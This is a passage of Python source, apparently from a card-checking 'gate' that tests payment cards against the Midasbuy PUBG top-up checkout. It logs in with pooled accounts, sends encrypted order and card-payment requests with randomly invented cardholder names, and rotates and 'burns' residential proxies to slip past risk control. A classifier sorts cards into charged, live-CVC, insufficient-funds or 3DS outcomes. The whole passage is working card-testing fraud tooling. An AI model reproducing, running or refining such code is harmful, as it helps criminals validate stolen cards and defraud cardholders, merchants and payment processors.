                    "Content-Type": "application/x-www-form-urlencoded",
                    "Origin": BASE, "Referer": f"{BASE}/payment-sdk",
                    "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
                }, timeout=30)
        except Exception as e:
            logger.error(f"[midas] step6: {e}"); return False
        if r.status_code != 200 or "Error-500" in r.text:
            logger.warning(f"[midas] step6 bad: {r.status_code}"); return False

        m_new = re.search(r'id="xMidasToken"[^>]*value="([^"]*)"', r.text)
        if m_new:
            self.new_ctoken = m_new.group(1)
        m_usp = re.search(r'window\.urlSearchParams\s*=\s*(\{.*?\});', r.text, re.S)
        if m_usp:
            try:
                usp = json.loads(m_usp.group(1))
                self._html_usp = usp
                poid = usp.get("payment_order_id") or usp.get("paymentOrderId")
                if poid:
                    self.payment_order_id = poid
            except Exception:
                pass
        if not self.payment_order_id:
            m_po = re.search(r'payment_order_id["\']?\s*[=:]\s*["\']([^"\']+)',
                             r.text)
            if m_po:
                self.payment_order_id = m_po.group(1)

        logger.info(
            f"[midas] step6 done new_ctoken={'yes' if self.new_ctoken else 'no'} "
            f"poid={self.payment_order_id}")
        return bool(self.new_ctoken)

    # ─── step 7: pay ─────────────────────────────────────────
    def step7_pay(self):
        if not self.new_ctoken:
            return {"result_type": "ERROR", "message": "no new_ctoken", "raw": None}

        new_session_key = Crypto.decrypt(self.new_ctoken)[:32]
        pagetoken = self.s.cookies.get("pagetoken", "")
        referer = (f"{BASE}/h5/overseah5/views/creditcard/index.html"
                   f"?paramsToken={self.params_token}")

        # refresh openid / role_id from urlSearchParams if present
        try:
            usp = self._html_usp or {}
            if usp.get("openid"):
                self.player["pubg_openid"] = usp["openid"]
            if usp.get("charac_no"):
                self.player["role_id"] = usp["charac_no"]
        except Exception:
            pass

        # 7.1 card_contract
        try:
            cencrypt = Crypto.aes(new_session_key,
                                  json.dumps({"appid": APP_ID,
                                              "pagetoken": pagetoken},
                                             separators=(',', ':')))
            r = self.s.get(f"{BASE}/h5/overseah5/creditcard/contract",
                           params={"encrypt_msg": cencrypt,
                                   "ctoken_ver": "1.0.1",
                                   "ctoken": self.new_ctoken},
                           headers={"Referer": referer,
                                    "Accept": "application/json"},
                           timeout=20)
            cj = r.json()
            d = cj.get("data") or []
            if isinstance(d, list) and d:
                self.contract_id = d[0].get("contract_id")
        except Exception:
            pass

        # 7.2 pci_hash
        pci_keys = ["openid", "openkey", "session_id", "session_type", "zoneid",
                    "txn_id", "bill_no", "action", "card_no"]
        now_ms = str(int(time.time() * 1000))
        inner = {"openid": "", "openkey": "nokey",
                 "session_id": "hy_gameid", "session_type": "st_dummy",
                 "zoneid": "1", "txn_id": "", "bill_no": "",
                 "action": "pci_hash", "card_no": self.card["number"]}
        inner_str = "&".join(f"{k}={inner.get(k,'')}" for k in pci_keys)
        enc_hex = Crypto.midaspay_encrypt_str(inner_str, sandbox=False)
        cb = "jsonp__h5pay" + now_ms[-8:]
        try:
            r = self.s.get(
                f"https://sgapi.midasbuy.com/v1/r/{APP_ID}/get_overseas_payinfo",
                params={"appid": APP_ID, "cgi_url": "sgapi.midasbuy.com",
                        "pf": "mds_android_browser-v3-android-midasweb-midasbuy-self.midasbuy_saas",
                        "pfkey": "pfkey", "from_h5": "1", "sandbox": "",
                        "session_token": now_ms,
                        "r": f"{random.random():.16f}",
                        "format": cb, "encrypt_msg": enc_hex,
                        "msg_len": str(len(inner_str))},
                headers={"Referer": referer}, timeout=30)
            pj = json.loads(_strip_jsonp(r.text))
            if pj.get("ret") == 0:
                self.card_hash = pj.get("card_hash")
                self.card_mask = pj.get("card_mask") or pj.get("cardbin")
        except Exception as e:
            logger.warning(f"[midas] pci_hash: {e}")
        if not self.card_hash:
            return {"result_type": "ERROR", "message": "card_hash failed",
                    "raw": None}

        card_bin = "".join(ch for ch in self.card_mask if ch.isdigit())[:6]

        _brands = _brand_candidates(self.card["number"])
        brand_lc, brand_uc = _brands[0]

        extend_obj = {
            "CardNum": self.card_hash,
            "CardMd5": hashlib.md5(self.card_hash.encode()).hexdigest(),
            "Cardbin": self.card_mask, "CardMask": self.card_mask,
            "CardNoMask": self.card_mask, "CVC": self.card["cvv"],
            "ExpiryMonth": self.card["expiry"].split("/")[0],
            "ExpiryYear": "20" + self.card["expiry"].split("/")[1],
            "Email": self.card["email"],
            "FirstName": self.card["first_name"],
            "LastName": self.card["last_name"],
            "FullName": f"{self.card['first_name']} {self.card['last_name']}",
            "BillingAddressCountry": self.player["region"],
            "BillingAddressCity": "N/A",
            "BillingAddressHouseNumberOrName": "1",
            "BillingAddressPostalCode": "00000",
            "BillingAddressStateOrProvince": "N/A",
            "BillingAddressStreet": "N/A", "Telephone": "",
            "ContractEntityId": "midasbuy_simple_sign",
        }
        card_extend_info_obj = {
            "brand": brand_uc, "cardbin": card_bin, "cardbrand": brand_uc,
            "cardMask": self.card_mask, "card_mask": self.card_mask,
        }
        browserinfo_str = json.dumps({
            "userAgent": UA, "acceptHeader": "*/*", "language": "en-US",
            "colorDepth": 24, "screenHeight": 2400, "screenWidth": 1080,
            "timeZoneOffset": -180, "javaEnabled": True,
        }, separators=(',', ':'))

        # 7.3 order
        real_openid = self.player.get("pubg_openid") or self.player["game_openid"]
        order_payload = {
            "type": "save", "buytype": "save", "appid": APP_ID,
            "overseas_cmd": "order",
            "pay_method": "os_midaspay:3",
            "channel": "os_midaspay_creditcard",
            "subchannel": "creditcard",
            "subchannel_name": "os_midaspay_creditcard",
            "currency_type": self.player["currency"],
            "country": self.player["region"],
            "productid": self.shelf_id,
            "shelf_product_id": self.shelf_id,
            "shop_id": "midasbuy", "platform": "android",
            "isShelfRule": "1", "zoneid": self.player["zoneid"],
            "server_id": self.player["server_id"],
            "charac_no": self.player["role_id"],
            "email": self.account["email"],
            "dataType": "json", "use_json": "1",
            "extend": extend_obj,
            "browserinfo": browserinfo_str,
            "drm_info": {"groupid": "check_in", "area": "Africa",
                         "country": self.player["region"], "muid": self.player["muid"],
                         "version": "3.0", "midasbuyArea": "Africa"},
            "mp_token": self.mp_token or "",
            "wf_info": {
                "client_type": "web",
                "origin": "https://www.midasbuy.com/",
                "return_url": "https://www.midasbuy.com/h5/overseah5/views/creditcard/nodehandler.html",
                "payment_order_id": "", "brand": "visa",
            },
            "cgi_extend": {
                "cybs_fp": "", "payment_order_id": "",
                "productid": self.shelf_id,
                "ca": self.ca, "num": "1",
                "signCmd": "0", "ContractId": "", "card_from_copy": "",
                "contractPayFrom": "", "tdrc_fp": "",
            },
            "product_num": "1", "producttype": "", "provide_type": "",
            "purchase_type": "", "service_code": "",
            "timezoneOffset": -180, "need_login": 1,
            "selected_brand": brand_lc, "pagetoken": pagetoken,
            "openid": real_openid,
            "sessionToken": self.s.cookies.get("UUID", ""),
            "promotions": "[]", "channel_promotion_list": "",
            "p_type": "", "product_list": "",
            "session_id": "hy_gameid", "session_type": "st_dummy",
            "sandbox": "", "app_metadata": "",
            "cardExtendInfo": card_extend_info_obj,
        }
        order_enc = Crypto.aes(new_session_key,
                                json.dumps(order_payload, separators=(',', ':')))
        order_j = None
        self._link_params = {}
        try:
            r = self.s.post(
                f"{BASE}/h5/overseah5/creditcard/mobile_overseas_common",
                data={"encrypt_msg": order_enc, "ctoken_ver": "1.0.1",
                      "ctoken": self.new_ctoken},
                headers={"Content-Type": "application/x-www-form-urlencoded",
                         "Origin": BASE, "Referer": referer,
                         "x-request-env": "online"}, timeout=30)
            order_j = json.loads(_strip_jsonp(r.text))
            logger.info(f"[midas] order resp: {json.dumps(order_j, ensure_ascii=False)[:800]}")
            if order_j.get("ret") == 2000:
                ec = str(order_j.get("err_code") or "")
                if ec == "0-2-0":
                    return {"result_type": "DECLINED",
                            "message": "Order risk (0-2-0) — account/IP flagged by risk engine",
                            "raw": order_j}
                return {"result_type": "DECLINED",
                        "message": f"Order failed (ret=2000, err={ec or 'n/a'})",
                        "raw": order_j}
            if order_j.get("ret") in (0, "0"):
                oi = ((order_j.get("data") or {}).get("orderInfo")
                      or order_j.get("orderInfo")
                      or (order_j.get("data") or {}).get("info")
                      or order_j.get("info") or {})
                link = oi.get("link")
                poid = (oi.get("order_no") or oi.get("payment_order_id")
                        or (order_j.get("data") or {}).get("payment_order_id")
                        or (order_j.get("data") or {}).get("order_id"))
                if link:
                    self._link_params = {k: v[0] for k, v in
                                         parse_qs(urlparse(link).query).items()}
                    if "payment_order_id" in self._link_params:
                        poid = self._link_params["payment_order_id"]
                if poid:
                    self.payment_order_id = poid

                # (تم حذف فحص الـregion — خلّي Midasbuy تختار البلد
                #  اللي الـproxy منه. الـcard-payment هيبعت نفس البلد.)
        except Exception as e:
            logger.warning(f"[midas] order: {e}")

        # Early-classify specific order failures
        if not self.payment_order_id and order_j is not None:
            order_msg = (order_j.get("msg") or "").lower()
            order_err = (order_j.get("err_code") or "").upper()
            if "QUERY_ROLE_INFO_ERROR" in order_err \
                    or "last logout time exceeds" in order_msg \
                    or "role info error" in order_msg:
                _dead_p = (self.player.get("openid")
                           or self.player.get("game_openid") or "")
                if _dead_p:
                    remove_player_from_txt(_dead_p)
                return {"result_type": "DECLINED",
                        "message": "Player inactive 1+ year — must open PUBG Mobile once before top-up",
                        "raw": order_j}
            if "choose another region" in order_msg:
                return {"result_type": "DECLINED",
                        "message": "Wrong region — retry with EG player",
                        "raw": order_j}

        # No payment_order_id → surface the real order error instead of
        # feeding a bogus poid to card-payment ("Invalid variant").
        if not self.payment_order_id:
            order_msg = ""
            if isinstance(order_j, dict):
                order_msg = (order_j.get("msg") or order_j.get("message") or "").strip()
            return {"result_type": "DECLINED",
                    "message": order_msg or "Order failed — no payment_order_id",
                    "raw": order_j}

        # 7.4 card-payment
        card_payload = {
            "overseas_cmd": "order", "pay_method": "os_midaspay:3",
            "channel": "os_midaspay_creditcard", "subchannel": "creditcard",
            "subchannel_name": "os_midaspay_creditcard",
            "type": "save", "buytype": "save", "appid": APP_ID,
            "currency_type": self.player["currency"],
            "country": self.player["region"],
            "productid": self.shelf_id,
            "shelf_product_id": self.shelf_id,
            "shop_id": "midasbuy", "platform": "android", "isShelfRule": "1",
            "zoneid": self.player["zoneid"],
            "server_id": self.player["server_id"],
            "charac_no": self.player["role_id"],
            "email": self.account["email"],
            "extend": _obj2qs(extend_obj),
            "cardExtendInfo": _obj2qs(card_extend_info_obj),
            "sessionId": self.s.cookies.get("UUID", ""),
            "selected_brand": brand_lc,
            "threedRecievePath": "/h5/overseah5/views/creditcard/nodehandler",
            "store_payment_method": False,
            "browserinfo": browserinfo_str,
            "payment_order_id": self.payment_order_id,
            **(self._link_params or {}),
        }
        if self.contract_id:
            card_payload["contract_id"] = self.contract_id

        url = "https://card.harvestsharp.com/apps/creditcard/api/v1/midaspay/card-payment"
        raw_resp = None
        _done = False
        for _blc, _buc in _brands:              # ← try each brand candidate
            _cei = {
                "brand": _buc, "cardbin": card_bin, "cardbrand": _buc,
                "cardMask": self.card_mask, "card_mask": self.card_mask,
            }
            card_payload["selected_brand"] = _blc
            card_payload["cardExtendInfo"] = _obj2qs(_cei)

            _payload_v2 = dict(card_payload)
            _payload_v2["extend"] = extend_obj
            _payload_v2["cardExtendInfo"] = _cei

            for tag, pl in (("qs", card_payload), ("obj", _payload_v2)):
                enc = Crypto.midaspay_encrypt(pl, sandbox=False)
                try:
                    r = self.s.post(url, data=enc, headers={
                        "Content-Type": "application/x-www-form-urlencoded",
                        "Origin": BASE, "Referer": referer,
                    }, timeout=30)
                    j = r.json()
                    raw_resp = j
                    data = j.get("data") or {}
                    if data.get("refusal_reason_code") != "INVALID_ARGUMENT":
                        _done = True
                        break
                except Exception as e:
                    logger.warning(f"[midas] card-pay[{tag}/{_blc}]: {e}")
            if _done:
                break

        if raw_resp is None:
            return {"result_type": "ERROR",
                    "message": "no card-payment response", "raw": None}
        logger.info(
            f"[midas] card-payment resp: "
            f"{json.dumps(raw_resp, ensure_ascii=False, default=str)[:1200]}")
        return _classify_midas(raw_resp)


# ── Classifier ───────────────────────────────────────────────
def _classify_midas(j):
    data = (j or {}).get("data") or {}
    refusal = str(data.get("refusal_reason_code", "")).upper()
    result_code = str(data.get("result_code", "")).upper()
    reason = str(data.get("refusal_reason") or data.get("refusalReason") or "")
    msg = str(data.get("message") or (j or {}).get("message") or reason)
    status = str(data.get("status") or (j or {}).get("status") or "").upper()
    order_id = data.get("order_id") or ""
    txn = (data.get("transaction_id") or data.get("transactionId")
           or (j or {}).get("transaction_id") or (j or {}).get("transactionId"))
    redirect = (data.get("redirect_url") or data.get("redirectUrl")
                or data.get("action_url") or data.get("actionUrl"))

    # ── 3DS challenge (harvestsharp: data.action.data.md + pa_req) ──
    action = data.get("action")
    if isinstance(action, dict):
        action_data = action.get("data") or {}
        _a_type = str(action.get("type") or "").upper()
        if action_data.get("md") or action_data.get("pa_req") \
                or _a_type in ("THREE_DS", "ADYENTHREEDS1", "ADYENTHREEDS2",
                               "THREEDS1", "THREEDS2"):
            ver = "3DS1" if "1" in _a_type else ("3DS2" if "2" in _a_type else "3DS")
            return {"result_type": "OTP",
                    "message": f"3DS Required ({ver}) — OTP needed 🔑",
                    "raw": j,
                    "three_ds": {
                        "md": action_data.get("md"),
                        "pa_req": action_data.get("pa_req"),
                        "type": _a_type,
                    }}

    combined = f"{refusal} {result_code} {msg}".upper()

    # Adyen shopper-action codes
    _3DS = ("REDIRECTSHOPPER", "IDENTIFYSHOPPER", "CHALLENGESHPER",
            "PENDINGSHOPPERACTION", "AWAITINGSHOPPERACTION")
    if any(c in combined for c in _3DS):
        return {"result_type": "DECLINED", "message": "3DS Required", "raw": j}

    if refusal == "SYSTEM_REVIEW" or "system review" in reason.lower():
        return {"result_type": "DECLINED",
                "message": "System Review (risk control) — retry with another midas account / proxy",
                "raw": j}

    if result_code in ("AUTHORISED", "CAPTURED", "APPROVED", "SUCCESS") \
            or status in ("SUCCESS", "CAPTURED", "AUTHORIZED", "APPROVED"):
        charge_msg = f"Approved ({result_code or status})"
        if order_id:
            amt = data.get("amount", "")
            cur = data.get("currency", "")
            charge_msg = f"Charged {amt} {cur} ({order_id})".strip()
        return {"result_type": "CHARGE", "message": charge_msg, "raw": j}

    if redirect or any(k in combined for k in ("3DS", "OTP", "CHALLENGE", "REDIRECT")):
        return {"result_type": "DECLINED", "message": "3DS Required", "raw": j}

    if txn and refusal not in ("INVALID_ARGUMENT", "DECLINED",
                                "DO_NOT_HONOR", "REFUSED", "SYSTEM_REVIEW"):
        return {"result_type": "CHARGE", "message": f"Charged ({txn})", "raw": j}

    full = f"{combined} {reason.upper()}"
    if any(k in full for k in ("INSUFFICIENT", "NOT_ENOUGH", "NOT ENOUGH",
                                "INSUFFICIENT_FUNDS", "OVER CREDIT",
                                "OVER LIMIT", "EXCEEDS LIMIT")):
        return {"result_type": "INSUFFICIENT_FUNDS",
                "message": reason or "Insufficient Funds", "raw": j}
    if any(k in full for k in ("INCORRECT_CVC", "INCORRECT CVV", "INVALID_CVC",
                                "INVALID CVV", "SECURITY_CODE", "SECURITY CODE",
                                "CVV MISMATCH", "CVC MISMATCH")):
        return {"result_type": "CCN",
                "message": reason or "Incorrect CVC", "raw": j}
    if any(k in full for k in ("EXPIRED", "EXPIRY")):
        return {"result_type": "EXPIRED",
                "message": reason or "Card Expired", "raw": j}
    if "INCORRECT_NUMBER" in refusal or "INVALID_NUMBER" in refusal:
        return {"result_type": "DECLINED",
                "message": "Incorrect Card Number", "raw": j}
    if "INTERNAL_ERROR" in refusal or "INTERNAL_ERROR" in msg.upper():
        return {"result_type": "ERROR",
                "message": f"INTERNAL_ERROR — {reason or msg or 'see log'}",
                "raw": j}
    # (تم حذف PROXY_MISMATCH — الرسائل دي بقت تُصنّف كـDECLINED عادي)
    return {"result_type": "DECLINED",
            "message": (reason or msg or refusal or result_code or "Declined")[:150],
            "raw": j}

# ── Public API ───────────────────────────────────────────────
def midas_lookup_player(openid, zoneid="1", region=None,
                        proxy_str=None, account_str=None, max_tries=3):
    """Lightweight lookup — steps 0-3 only. Returns charac_name or ''."""
    player = {
        "openid": str(openid), "game_openid": str(openid),
        "zoneid": str(zoneid), "server_id": str(zoneid),
        "region": (region or get_country()).lower(),    
    }
    dummy_card = {
        "number": "4242424242424242", "expiry": "12/28", "cvv": "123",
        "first_name": "x", "last_name": "x", "email": "x@x.com",
    }
    for _ in range(max_tries):
        acc_str = account_str or get_next_awake_midas_account()
        if not acc_str:
            break
        email_pw = acc_str.split(":", 1)
        if len(email_pw) != 2:
            continue
        account = {"email": email_pw[0].strip(),
                   "password": email_pw[1].strip()}
        try:
            m = Midas(account, player, dummy_card, proxy_str)
            if not m.step0_create_session(): continue
            if not m.step1_login(): continue
            if not m.step2_ctoken(): continue
            if not m.step3_getcharac(): continue
            name = m.player.get("username") or ""
            if name and name != "Player":
                return name
        except Exception as e:
            logger.warning(f"[midas] lookup err: {e}")
            continue
    return ""


def midas_check(ccx, player, proxy_str=None, account_str=None):
    """Main entry — v52 flow. Returns MONTANA dict with player_name."""
    proxy_display = "Direct"
    if proxy_str:
        try:
            from gates.luma import get_proxy_display_name
            proxy_display = get_proxy_display_name(proxy_str)
        except Exception:
            proxy_display = proxy_str

    # Parse card
    try:
        parts = re.sub(r"[^0-9|]+", "", ccx).split("|")
        if len(parts) < 4:
            return {"status": "declined", "message": "Invalid card format",
                    "result_type": "ERROR", "card_info": {},
                    "proxy_ip": proxy_display}
        number, month, year, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
        yy = year[-2:] if len(year) == 4 else year
        card = {
            "number": number, "expiry": f"{month}/{yy}", "cvv": cvv,
            "first_name": random.choice(["John", "Mark", "David", "James", "Robert"]),
            "last_name": random.choice(["Smith", "James", "Brown", "Wilson", "Taylor"]),
            "email": f"user{random.randint(1000, 9999)}@gmail.com",
        }
    except Exception as e:
        return {"status": "declined", "message": f"parse: {e}",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

    card_info = {}
    try:
        b = get_cached_bin_info(number)
        card_info = {
            "scheme": b.get("brand", "Unknown"),
            "type": b.get("type", "Unknown"),
            "country_full_name": b.get("country_name", "Unknown"),
            "country_flag": b.get("country_flag", "🌍"),
            "bank_name": b.get("bank", "Unknown"),
            "level": b.get("level", "Unknown"),
            "bin_format": b.get("bin_format", f"{number[:6]} - Unknown"),
        }
    except Exception:
        pass

    # Player dict
    player_d = dict(player or {})
    if not player_d.get("openid") and player_d.get("game_openid"):
        player_d["openid"] = player_d["game_openid"]
    if not player_d.get("openid"):
        return {"status": "error", "message": "No player openid",
                "result_type": "ERROR", "card_info": card_info,
                "proxy_ip": proxy_display}

    # ── Build per-session proxy pool (one different proxy per attempt) ──
    try:
        from gates.shopify.shopi import load_proxies
        all_proxies = load_proxies(force_reload=True) or []
    except Exception:
        all_proxies = []

    # proxy_str (if given) is a HINT — tried first, but other proxies stay available
    ordered = []
    if proxy_str and not _is_burned(proxy_str):
        ordered.append(proxy_str)

    others = [p for p in all_proxies
              if p != proxy_str and not _is_burned(p)]
    random.shuffle(others)
    ordered.extend(others)

    session_pool = ordered

    if not session_pool:
        return {"status": "error",
                "message": f"no unburned proxy (burned={_burned_count()}) — add fresh residential proxies",
                "result_type": "ERROR", "card_info": card_info,
                "proxy_ip": "Direct", "player_name": "",
                "used_account": None}

    # Pinned account → 1 attempt; else up to 5, capped by available proxies
    if account_str:
        max_tries = 1
    else:
        max_tries = min(5, len(_accounts) or 1)
    max_tries = min(max_tries, len(session_pool))

    last_error = "no attempts"
    logger.info(f"[midas] session pool: {len(session_pool)} proxies, "
                f"burned={_burned_count()}, max_tries={max_tries}")

    for attempt_idx in range(max_tries):
        acc_str = account_str or get_next_awake_midas_account()
        if not acc_str:
            break
        email_pw = acc_str.split(":", 1)
        if len(email_pw) != 2:
            continue

        # ONE different proxy per attempt — pop from the session pool
        cur_proxy = session_pool.pop(0)
        kind = "proxy"

        logger.info(
            f"[midas] attempt {attempt_idx+1}/{max_tries} | "
            f"account={email_pw[0]} | proxy={cur_proxy[:40]}"
        )

        account = {"email": email_pw[0].strip(),
                   "password": email_pw[1].strip()}
        try:
            m = Midas(account, player_d, card, cur_proxy)

            def _is_proxy_dead(err):
                if kind != "proxy" or not cur_proxy:
                    return False
                e = str(err).lower()
                hard = ("tunnel failed", "response 407", "response 400",
                        "response 405", "response 401", "forbidden")
                soft = ("connection reset", "connection was reset",
                        "recv failure", "response 408", "timed out",
                        "timeout", "failed to perform", "reset by peer")
                try:
                    from gates.shopify.shopi import remove_dead_proxy, note_proxy_failure
                except Exception:
                    return False
                if any(k in e for k in hard):
                    remove_dead_proxy(cur_proxy)
                    return True
                if any(k in e for k in soft):
                    if note_proxy_failure(cur_proxy, threshold=2):
                        remove_dead_proxy(cur_proxy)
                    return True
                return False
            res0 = m.step0_create_session()
            if res0 is not True:
                last_error = f"step0[{kind}] {res0}"
                if kind == "proxy" and cur_proxy and _is_proxy_dead(res0):
                    try:
                        from gates.shopify.shopi import remove_dead_proxy
                        remove_dead_proxy(cur_proxy)
                    except Exception:
                        pass
                continue

            res1 = m.step1_login()
            if res1 is not True:
                last_error = f"step1[{kind}] {res1}"
                burned = getattr(m, "risk_blocked", False)
                if burned:
                    _burn_proxy(cur_proxy, reason="login-70001")
                elif _is_proxy_dead(res1):
                    _burn_proxy(cur_proxy, reason="dead")
                continue

            # NOTE: DON'T increment quota yet — login alone is not a check.
            # Quota burns only when a real card verdict comes back (step7).

            if not m.step2_ctoken():
                last_error = "ctoken failed"; continue
            if not m.step3_getcharac():
                if getattr(m, "risk_blocked", False):
                    sleep_account(acc_str, 3600, reason="GETCHARAC_RISK")
                    _burn_proxy(cur_proxy, reason="getCharac-1101")
                    last_error = f"getCharac risk ({getattr(m, 'risk_action', '1101')})"
                else:
                    last_error = "getCharac failed"
                continue
            if not m.step4_shelves():
                last_error = "shelves failed"; continue
            m.step5_merchant()
            if not m.step6_payment_page():
                last_error = "payment page failed"; continue
            result = m.step7_pay()

            rt = result["result_type"]
            msg_low = str(result.get("message", "")).lower()

            # Only real card verdicts consume the 5-check quota.
            # WRONG_REGION / SYSTEM_REVIEW / ERROR → no burn.
            if rt in ("CHARGE", "CCN", "INSUFFICIENT_FUNDS", "EXPIRED", "OTP"):
                increment_account_usage(acc_str)
            # ✨ SYSTEM_REVIEW → نايم 24 ساعة
            if "system review" in msg_low or "system_review" in msg_low:
                sleep_account(acc_str, MIDAS_SLEEP_SECONDS,
                              reason="SYSTEM_REVIEW")
            status = ("approved"
                      if rt in ("INSUFFICIENT_FUNDS", "CCN",
                                "EXPIRED", "OTP", "CHARGE")
                      else ("error" if rt == "ERROR" else "declined"))
            out = {
                "status": status, "message": result["message"],
                "result_type": rt, "card_info": card_info,
                "proxy_ip": proxy_display,
                "player_name": m.player.get("username") or "",
                "used_account": acc_str,
            }
            if result.get("three_ds"):
                out["three_ds"] = result["three_ds"]
            return out
        except Exception as e:
            last_error = str(e)[:100]
            logger.warning(f"[midas] attempt {attempt+1} err: {last_error}")
            continue
    try:
        from gates.shopify.shopi import load_proxies
        pool_left = len(load_proxies(force_reload=True) or [])
    except Exception:
        pool_left = -1

    burned = _burned_count()
    hint = f" | burned {burned}"
    if pool_left == 0 or burned >= 5:
        hint += " | POOL EXHAUSTED — add residential proxies with /addproxy"
    elif pool_left > 0 and pool_left < 5:
        hint += f" | pool low ({pool_left} left)"

    return {"status": "error",
            "message": f"Session failed: {last_error}{hint}",
            "result_type": "ERROR", "card_info": card_info,
            "proxy_ip": proxy_display, "player_name": "",
            "used_account": None}